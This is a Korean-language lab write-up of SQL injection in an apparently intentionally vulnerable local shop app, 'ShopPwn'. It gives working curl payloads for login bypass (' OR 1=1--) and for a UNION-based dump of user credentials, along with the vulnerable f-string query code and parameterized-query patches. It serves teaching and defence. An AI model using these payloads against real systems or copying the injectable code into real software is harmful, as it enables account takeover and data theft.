# SQL Injection — ShopPwn Write-up

## 개요
- **취약점:** SQL Injection (CWE-89)
- **영향:** 인증 우회, 전체 DB 데이터 탈취
- **엔드포인트:** `GET /products?search=`, `POST /auth/login`

## 재현 방법

### 로그인 우회
```bash
curl -X POST http://localhost:8000/auth/login \
  -d "username=' OR 1=1--&password=anything" -D -
# 응답: 302 + Set-Cookie (로그인 성공)
```

### UNION-based 데이터 탈취
```bash
curl -G http://localhost:8000/products \
  --data-urlencode "search=' UNION SELECT id,username,password,email,role,NULL FROM users--"
```

## 취약한 코드 (`app/vulns/sqli.py`)
```python
# 로그인: 사용자 입력을 SQL 문자열에 직접 삽입
query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
result = conn.execute(text(query))

# 검색: LIKE 절에 입력값 직접 삽입
query = f"SELECT * FROM products WHERE name LIKE '%{search_term}%'"
result = conn.execute(text(query))
```

## 패치 코드
```python
# 로그인: Parameterized query 사용
result = conn.execute(
    text("SELECT * FROM users WHERE username=:u AND password=:p"),
    {"u": username, "p": password}
)

# 검색: 바인딩 파라미터로 LIKE 처리
result = conn.execute(
    text("SELECT * FROM products WHERE name LIKE :term"),
    {"term": f"%{search_term}%"}
)
```

## 원인 / 영향 / 대응
- **원인:** 사용자 입력을 SQL 문자열에 직접 삽입 (f-string interpolation)
- **영향:** 인증 완전 우회, DB 전체 데이터 탈취, 데이터 변조/삭제 가능
- **대응:** Parameterized query / ORM 사용, 입력값 화이트리스트 검증, 최소 권한 DB 계정 사용
